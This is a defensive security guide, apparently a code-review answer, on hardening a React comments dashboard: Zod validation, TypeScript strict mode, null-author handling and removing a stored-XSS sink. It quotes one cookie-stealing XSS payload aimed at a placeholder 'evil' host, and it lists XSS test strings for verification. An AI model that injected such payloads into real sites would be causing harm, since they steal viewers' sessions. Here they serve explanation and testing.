# Hardening the comments dashboard: runtime types, XSS and optional authors

## Diagnosis

1. **`as Comment[]` on fetched JSON** is a compile-time assertion only. Nothing checks the data at runtime, so a missing field, a wrong type, `null`, or an error-shaped payload (`{ error: "..." }`) flows into the UI as if it were valid. The type system is lying to you at the most important boundary.
2. **`strict: false`** turns off `strictNullChecks`, `noImplicitAny` and friends. That is why `author` can be `undefined` without the compiler saying so. The non-null assertions (`author!.name`) silence whatever protection is left.
3. **`dangerouslySetInnerHTML` with comment text** is stored XSS. Any user can post `<img src=x onerror=fetch('//evil?c='+document.cookie)>`, and it runs for every viewer of the dashboard. That includes admins, so it can lead to session theft and actions taken as the victim.
4. **Deleted users** come back as `author: null` or with no author field. `author!.name` throws a `TypeError`, and without an error boundary the whole React tree unmounts.

## Fixes

### 1. Validate at the boundary and derive types from the schema

Use a runtime schema library. Zod is shown here; Valibot or ArkType are lighter alternatives.

```ts
import { z } from "zod";

const Author = z.object({
  id: z.string(),
  name: z.string(),
  avatarUrl: z.string().url().optional(),
});

export const CommentSchema = z.object({
  id: z.string(),
  body: z.string().max(10_000),
  createdAt: z.coerce.date(),
  author: Author.nullable().optional(), // deleted users
});
export type Comment = z.infer<typeof CommentSchema>;

export async function fetchComments(signal?: AbortSignal): Promise<Comment[]> {
  const res = await fetch("/api/comments", { signal, headers: { Accept: "application/json" } });
  if (!res.ok) throw new Error(`GET /api/comments failed: ${res.status}`);
  const json: unknown = await res.json();
  const parsed = z.array(CommentSchema).safeParse(json);
  if (!parsed.success) {
    console.error("Invalid comments payload", parsed.error.issues); // no PII in logs
    throw new Error("Invalid comments payload");
  }
  return parsed.data;
}
```

Other options: parse each item on its own and drop the invalid ones (more forgiving), or generate the schemas from the server's OpenAPI spec so client and server can't drift apart.

### 2. Turn on strict mode

```jsonc
// tsconfig.json
{
  "compilerOptions": {
    "strict": true,
    "noUncheckedIndexedAccess": true,
    "exactOptionalPropertyTypes": true,
    "useUnknownInCatchVariables": true
  }
}
```

A large codebase can migrate one folder at a time: a strict `tsconfig` for new and clean paths, or `typescript-strict-plugin` with per-file opt-in. Add the ESLint rules `@typescript-eslint/no-non-null-assertion`, `no-unsafe-*` and `consistent-type-assertions` (with `assertionStyle: "never"` for object literals) so the patterns can't come back.

### 3. Handle missing authors explicitly

```tsx
function AuthorLabel({ author }: { author: Comment["author"] }) {
  if (!author) return <span className="author author--deleted">Deleted user</span>;
  return <span className="author">{author.name}</span>;
}
```

Replace every `author!.x` with narrowing or `author?.name ?? "Deleted user"`. Strict mode will point to each one. Also put an `ErrorBoundary` around the comments list, so one unexpected render error doesn't blank the dashboard.

### 4. Keep bold formatting without raw HTML

The best option is **not to treat user content as HTML at all**. Store plain text or a small markup subset, and render it to React elements:

```tsx
// Supports **bold** only; everything else is rendered as text (auto-escaped by React)
export function FormattedBody({ text }: { text: string }) {
  const parts = text.split(/(\*\*[^*]+\*\*)/g);
  return (
    <>
      {parts.map((p, i) =>
        p.startsWith("**") && p.endsWith("**") && p.length > 4
          ? <strong key={i}>{p.slice(2, -2)}</strong>
          : <Fragment key={i}>{p}</Fragment>
      )}
    </>
  );
}
```

For richer Markdown, use `react-markdown` **without** `rehype-raw`, with `allowedElements={["strong","em","p","br"]}` and `unwrapDisallowed`. It builds React elements, so raw HTML is never injected.

If the API already stores HTML and you can't migrate yet, sanitise with an allow-list before injecting:

```tsx
import DOMPurify from "dompurify";
const clean = DOMPurify.sanitize(comment.body, {
  ALLOWED_TAGS: ["b", "strong", "em", "i", "br", "p"],
  ALLOWED_ATTR: [],
});
<div dangerouslySetInnerHTML={{ __html: clean }} />
```

Sanitise on the server as well (at write time, for example with `sanitize-html`, or DOMPurify under jsdom), because other clients may consume the API. As defence in depth, add a **Content-Security-Policy** (`script-src 'self'`, no `unsafe-inline`, `object-src 'none'`). Consider **Trusted Types** (`require-trusted-types-for 'script'`) so any remaining raw `innerHTML` sink fails closed.

## Verification

- **Type checking:** `tsc --noEmit` with strict mode passes. CI fails on new `any`, `!` or `as` casts of API data (ESLint).
- **Boundary unit tests** (Vitest):
  ```ts
  it("rejects malformed payloads", async () => {
    mockFetch({ error: "boom" });
    await expect(fetchComments()).rejects.toThrow("Invalid comments payload");
  });
  it("accepts deleted authors", async () => {
    mockFetch([{ id: "1", body: "hi", createdAt: "2026-01-01T00:00:00Z", author: null }]);
    expect((await fetchComments())[0].author).toBeNull();
  });
  ```
- **XSS render tests** (React Testing Library): render a comment whose body is `<img src=x onerror="window.__xss=1">**bold**<script>window.__xss=1</script>`. Assert `container.querySelector("img, script") === null`, `window.__xss === undefined`, and that `screen.getByText("bold").tagName === "STRONG"`. Also run a set of known payloads (the OWASP XSS filter evasion cheat sheet): `javascript:` URLs, SVG `onload`, and mutation-XSS cases if DOMPurify is used.
- **Deleted-user test:** rendering a comment with no author shows "Deleted user" and doesn't throw.
- **E2E** (Playwright): post a malicious comment through the API, load the dashboard as another user, and assert that no dialog or console error fires and no CSP violation report appears. Check that the CSP header is present.

## Trade-offs and uncertainty

- **Markdown subset vs sanitised HTML:** rendering to React elements removes the injection sink entirely, but it needs a data migration if existing comments are HTML. DOMPurify keeps the existing data working, but it is a parser-differential risk and must be kept up to date.
- **Strict validation** (failing the whole list) vs **lenient** (dropping invalid items): strict surfaces contract bugs early; lenient keeps the UI available. I'd use lenient plus telemetry for display data.
- Zod adds about 12–15 kB gzipped. Valibot is much smaller if bundle size matters.
- Enabling `strict` will surface errors across the codebase. Budget time for it, or migrate incrementally.
- I assumed the server doesn't already sanitise comments. Even if it does, client-side safe rendering is still warranted.
